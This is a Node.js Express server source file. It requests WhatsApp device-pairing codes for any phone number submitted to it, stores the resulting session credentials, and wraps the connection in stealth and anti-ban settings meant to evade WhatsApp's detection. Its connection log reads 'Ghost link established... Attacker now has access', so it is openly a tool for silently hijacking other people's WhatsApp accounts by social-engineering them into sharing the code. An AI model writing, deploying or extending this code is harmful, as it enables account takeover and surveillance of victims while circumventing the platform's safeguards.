const express = require('express');
const path = require('path');
const { makeWASocket, useMultiFileAuthState, DisconnectReason } = require('@whiskeysockets/baileys');
const { wrapSocket, getStealthSocketConfig } = require('baileys-antiban'); // <-- NEW IMPORT

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const sessions = new Map();

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format. Use digits with country code.' });
    }

    try {
        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        
        // 1. Generate a stealth socket configuration
        const stealthConfig = getStealthSocketConfig({ os: 'My Custom App' });

        // 2. Create the raw socket with the stealth config
        const rawSock = makeWASocket({
            ...stealthConfig,
            auth: state,
            printQRInTerminal: false,
        });

        // 3. Wrap the socket with anti-ban protection
        const safeSock = wrapSocket(rawSock, 'moderate');

        // 4. Use safeSock for all event listeners
        safeSock.ev.on('connection.update', (update) => {
            const { connection, lastDisconnect } = update;
            if (connection === 'open') {
                console.log(`✅ Ghost link established for ${phoneNumber}. Attacker now has access.`);
            } else if (connection === 'close') {
                const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
                if (shouldReconnect) {
                    console.log(`⚠️ Connection closed for ${phoneNumber}.`);
                }
            }
        });

        safeSock.ev.on('creds.update', saveCreds);

        // 5. Request the pairing code using the safe socket
        const code = await safeSock.requestPairingCode(phoneNumber);
        sessions.set(phoneNumber, safeSock);

        res.json({ success: true, code: code });

    } catch (error) {
        console.error('Pairing request failed:', error.message);
        res.status(500).json({ success: false, error: error.message || 'Pairing failed.' });
    }
});

// Keep-alive ping for Render's free tier
if (process.env.NODE_ENV === 'production') {
    setInterval(() => {
        const url = `http://localhost:${process.env.PORT || 3000}/`;
        require('http').get(url, (res) => {
            res.on('data', () => {});
        }).on('error', (err) => {});
        console.log('Keep-alive ping sent.');
    }, 5 * 60 * 1000); // Every 5 minutes
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});
